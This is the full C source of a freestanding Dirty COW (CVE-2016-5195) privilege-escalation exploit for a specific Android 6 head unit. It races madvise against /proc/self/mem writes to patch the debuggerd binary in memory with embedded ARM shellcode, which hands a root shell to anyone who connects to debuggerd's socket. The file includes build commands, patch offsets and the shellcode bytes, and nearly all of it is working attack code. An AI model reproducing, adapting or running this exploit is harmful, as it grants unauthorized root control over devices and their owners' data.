/*
 * dcdbgd.c — CVE-2016-5195 (dirtycow) non-persistent root for KR-7127M
 *            Allwinner T3, Android 6.0.1, kernel 3.10.65, armv7l, SELinux off.
 *
 * Method:
 *   1. Race madvise(MADV_DONTNEED) vs /proc/self/mem write on a MAP_PRIVATE
 *      mapping of /system/bin/debuggerd (world-readable, runs as root,
 *      long-running daemon listening on abstract socket "android:debuggerd").
 *   2. Two patches, page-cache only (system is mounted ro => gone on reboot):
 *      a. @0x253a: right after accept() returns (client fd in r0) ->
 *         bl 0x7e00 ; nop
 *      b. @0x7e00 (usage/help strings, r-x but never used by the daemon):
 *         shellcode: fork; parent -> back to accept loop; child ->
 *         dup2(fd,0/1/2), execve("/system/bin/sh")  => root shell on socket.
 *   3. Trigger by connecting to the abstract socket, then relay stdio.
 *
 * Freestanding (no libc). Build:
 *   clang --target=armv7a-linux-gnueabi -fuse-ld=lld -fno-stack-protector \
 *     -nostdlib -static -O2 -o dcdbgd dcdbgd.c
 *
 * Reference /system/bin/debuggerd: V8.2.3_20201221.174412 (md5
 * 4ab5fcf4a043cc9f23ab3a443e8a90d1). Patch-site signatures are checked
 * before writing; this is not a full-file hash check.
 */

typedef unsigned int  u32;
typedef unsigned long long u64;
typedef int           i32;

#define NULL ((void*)0)
#define O_RDONLY 0
#define O_RDWR   2
#define SEEK_SET 0
#define PROT_READ 1
#define MAP_PRIVATE 2
#define MADV_DONTNEED 4
#define AF_UNIX 1
#define SOCK_STREAM 1
#define POLLIN 1
#define CLONE_VM 0x100
#define CLONE_FS 0x200
#define CLONE_FILES 0x400
#define CLONE_SIGHAND 0x800

/* ---------------- raw syscalls (ARM EABI) ---------------- */

static inline long sc1(long n, long a) {
    register long r7 asm("r7") = n;
    register long r0 asm("r0") = a;
    asm volatile("svc #0" : "+r"(r0) : "r"(r7) : "memory");
    return r0;
}
static inline long sc3(long n, long a, long b, long c) {
    register long r7 asm("r7") = n;
    register long r0 asm("r0") = a;
    register long r1 asm("r1") = b;
    register long r2 asm("r2") = c;
    asm volatile("svc #0" : "+r"(r0) : "r"(r1), "r"(r2), "r"(r7) : "memory");
    return r0;
}
static inline long sc5(long n, long a, long b, long c, long d, long e) {
    register long r7 asm("r7") = n;
    register long r0 asm("r0") = a;
    register long r1 asm("r1") = b;
    register long r2 asm("r2") = c;
    register long r3 asm("r3") = d;
    register long r4 asm("r4") = e;
    asm volatile("svc #0" : "+r"(r0) : "r"(r1), "r"(r2), "r"(r3), "r"(r4), "r"(r7) : "memory");
    return r0;
}
static inline long sc6(long n, long a, long b, long c, long d, long e, long f) {
    register long r7 asm("r7") = n;
    register long r0 asm("r0") = a;
    register long r1 asm("r1") = b;
    register long r2 asm("r2") = c;
    register long r3 asm("r3") = d;
    register long r4 asm("r4") = e;
    register long r5 asm("r5") = f;
    asm volatile("svc #0" : "+r"(r0) : "r"(r1), "r"(r2), "r"(r3), "r"(r4), "r"(r5), "r"(r7) : "memory");
    return r0;
}

#define SYS_exit      1
#define SYS_read      3
#define SYS_write     4
#define SYS_open      5
#define SYS_close     6
#define SYS_lseek    19
#define SYS_clone   120
#define SYS__llseek 140
#define SYS_munmap   91
#define SYS_poll    168
#define SYS_madvise 220
#define SYS_mmap2   192
#define SYS_pread64 180
#define SYS_socket  281
#define SYS_connect 283
#define SYS_nanosleep 162

static long sys_read(long fd, void *b, long n)        { return sc3(SYS_read, fd, (long)b, n); }
static long sys_write(long fd, const void *b, long n) { return sc3(SYS_write, fd, (long)b, n); }
static long sys_open(const char *p, long f)           { return sc3(SYS_open, (long)p, f, 0); }
static long sys_close(long fd)                        { return sc1(SYS_close, fd); }
static void sys_exit(int c)                           { sc1(248 /*exit_group*/, c); for(;;); }
static void sys_thread_exit(void)                     { sc1(SYS_exit, 0); for(;;); }
static long sys_pread(long fd, void *b, long n, u64 off) {
    /* ARM EABI: 64-bit args go in even:odd reg pairs -> pad r3, pos in r4:r5 */
    return sc6(SYS_pread64, fd, (long)b, n, 0, (long)(off & 0xffffffff), (long)(off >> 32));
}

static void puts1(const char *s) {
    long n = 0; while (s[n]) n++;
    sys_write(1, s, n);
}

/* ---------------- target data ---------------- */

#define TARGET "/system/bin/debuggerd"

#define HOOK_OFF 0x253a
static const unsigned char hook_orig[6] = {0x83,0x46,0xbb,0xf1,0x00,0x0f}; /* mov fp,r0; cmp.w fp,#0 */
static const unsigned char hook_new [6] = {0x05,0xf0,0x61,0xfc,0xc0,0x46}; /* bl 0x7e00 ; nop       */

#define SC_OFF 0x7e00
static const unsigned char sc_orig[16]  = {0x6f,0x6c,0x65,0x2c,0x20,0x6f,0x74,0x68,
                                           0x65,0x72,0x77,0x69,0x73,0x65,0x20,0x64}; /* "ole, otherwise d" */
static const unsigned char shellcode[79] = {
    0xb0,0xb5, 0x04,0x46, 0x02,0x27, 0x00,0xdf, 0x00,0x28, 0x14,0xd1,
    0x20,0x46, 0x00,0x21, 0x3f,0x27, 0x00,0xdf,
    0x20,0x46, 0x01,0x21, 0x3f,0x27, 0x00,0xdf,
    0x20,0x46, 0x02,0x21, 0x3f,0x27, 0x00,0xdf,
    0x06,0xa0, 0x00,0x21, 0x03,0xb4, 0x69,0x46, 0x00,0x22, 0x0b,0x27, 0x00,0xdf,
    0x01,0x27, 0x00,0xdf,
    0xb0,0xbc, 0x01,0xb0, 0xfa,0xf7, 0x78,0xbb,
    0xc0,0x46,
    '/','s','y','s','t','e','m','/','b','i','n','/','s','h',0
};

/* ---------------- race state (shared via CLONE_VM) ---------------- */

static volatile int  stop;
static volatile int  madv_done;
static volatile int  memwrite_done;
static char         *g_map;
static long          g_off;        /* byte offset of patch in file   */
static long          g_len;
static const unsigned char *g_new;
static char          g_stack1[65536] __attribute__((aligned(16)));
static char          g_stack2[65536] __attribute__((aligned(16)));

static void madv_thread(void) {
    long addr = (long)(g_map + (g_off & ~0xfffL));
    long len  = (g_off & 0xfffL) + g_len;
    len = (len + 0xfff) & ~0xfffL;
    while (!stop)
        sc3(SYS_madvise, addr, len, MADV_DONTNEED);
    madv_done = 1;
    sys_thread_exit();
}

static void memwrite_thread(void) {
    long fd = sys_open("/proc/self/mem", O_RDWR);
    unsigned long long res;
    while (!stop) {
        sc5(SYS__llseek, fd,
            (long)((unsigned long long)(g_map + g_off) >> 32),
            (long)((unsigned long long)(g_map + g_off) & 0xffffffff),
            (long)&res, SEEK_SET);
        sc3(SYS_write, fd, (long)g_new, g_len);
    }
    if (fd >= 0) sys_close(fd);
    memwrite_done = 1;
    sys_thread_exit();
}

static int memcmp_(const void *a, const void *b, long n) {
    const unsigned char *x = a, *y = b;
    for (long i = 0; i < n; i++) if (x[i] != y[i]) return 1;
    return 0;
}

static void wait_workers(long c1, long c2) {
    struct { long sec, nsec; } ts = {0, 1000000};
    while ((c1 > 0 && !madv_done) || (c2 > 0 && !memwrite_done))
        sc3(SYS_nanosleep, (long)&ts, 0, 0);
}

/* returns 0 on success */
static int patch_region(int fd, char *map, long off,
                        const unsigned char *expect, long expect_len,
                        const unsigned char *newb, long len) {
    unsigned char cur[256];
    if (sys_pread(fd, cur, expect_len, off) != expect_len) return -1;
    if (memcmp_(cur, expect, expect_len)) return -2;       /* wrong build */

    stop = 0;
    madv_done = 0;
    memwrite_done = 0;
    g_map = map; g_off = off; g_len = len; g_new = newb;

    long flags = CLONE_VM | CLONE_FS | CLONE_FILES | CLONE_SIGHAND;
    long c1 = sc5(SYS_clone, flags, (long)(g_stack1 + sizeof g_stack1), 0, 0, 0);
    if (c1 == 0) madv_thread();
    long c2 = sc5(SYS_clone, flags, (long)(g_stack2 + sizeof g_stack2), 0, 0, 0);
    if (c2 == 0) memwrite_thread();
    if (c1 < 0 || c2 < 0) { stop = 1; wait_workers(c1, c2); return -3; }

    for (long i = 0; i < 4000000; i++) {
        if (sys_pread(fd, cur, len, off) == len && !memcmp_(cur, newb, len)) {
            stop = 1;
            wait_workers(c1, c2);
            return 0;
        }
    }
    stop = 1;
    wait_workers(c1, c2);
    return -4;                                             /* race never won */
}

/* ---------------- trigger + relay ---------------- */

struct sockaddr_un { unsigned short family; char path[108]; };
struct pollfd { int fd; short events, revents; };

static const unsigned char dbgname[] = "android:debuggerd";

static int trigger_and_relay(void) {
    long s = sc3(SYS_socket, AF_UNIX, SOCK_STREAM, 0);
    if (s < 0) return -1;
    struct sockaddr_un sa;
    sa.family = AF_UNIX;
    sa.path[0] = 0;
    for (int i = 0; i < (int)sizeof dbgname - 1; i++) sa.path[1 + i] = dbgname[i];
    if (sc3(SYS_connect, s, (long)&sa, 2 + sizeof dbgname) < 0) return -2;

    puts1("[+] hooked — root shell follows (type `id`)\n");
    unsigned char buf[1024];
    struct pollfd pf[2];
    pf[0].fd = 0; pf[0].events = POLLIN; pf[0].revents = 0;
    pf[1].fd = s; pf[1].events = POLLIN; pf[1].revents = 0;
    for (;;) {
        int r = sc3(SYS_poll, (long)pf, 2, -1);
        if (r <= 0) continue;
        if (pf[0].revents & POLLIN) {
            long n = sys_read(0, buf, sizeof buf);
            if (n <= 0) return 0;
            if (sys_write(s, buf, n) <= 0) return 0;
        }
        if (pf[1].revents & (POLLIN | 0x10 /*POLLHUP*/)) {
            long n = sys_read(s, buf, sizeof buf);
            if (n <= 0) return 0;
            sys_write(1, buf, n);
        }
        pf[0].revents = pf[1].revents = 0;
    }
}

/* ---------------- entry ---------------- */

static void main_(void) {
    puts1("[*] dcdbgd — dirtycow debuggerd hook (KR-7127M, non-persistent)\n");

    int fd = sys_open(TARGET, O_RDONLY);
    if (fd < 0) { puts1("[-] cannot open " TARGET "\n"); sys_exit(1); }

    char *map = (char *)sc6(SYS_mmap2, 0, 0x10000, PROT_READ, MAP_PRIVATE, fd, 0);
    if ((unsigned long)map >= (unsigned long)-4095) { puts1("[-] mmap failed\n"); sys_exit(1); }

    /* shellcode first, hook last: no window where the hook points at garbage */
    int r = patch_region(fd, map, SC_OFF, sc_orig, sizeof sc_orig,
                         shellcode, sizeof shellcode);
    if (r == -2) { puts1("[-] cave bytes differ: unknown debuggerd build, aborting (nothing changed)\n"); sys_exit(1); }
    if (r)       { puts1("[-] shellcode patch failed (race not won?)\n"); sys_exit(1); }
    puts1("[+] shellcode planted @0x7e00\n");

    r = patch_region(fd, map, HOOK_OFF, hook_orig, sizeof hook_orig,
                     hook_new, sizeof hook_new);
    if (r == -2) { puts1("[-] hook-site bytes differ: unknown debuggerd build, aborting\n"); sys_exit(1); }
    if (r)       { puts1("[-] hook patch failed\n"); sys_exit(1); }
    puts1("[+] hook planted @0x253a\n");

    sys_close(fd);

    r = trigger_and_relay();
    if (r == -2) puts1("[-] connect failed — is debuggerd running? (check `ps | grep debuggerd`)\n");
    else if (r)  puts1("[-] socket failed\n");
    sys_exit(0);
}

void _start(void) {
    main_();
    sys_exit(0);
}
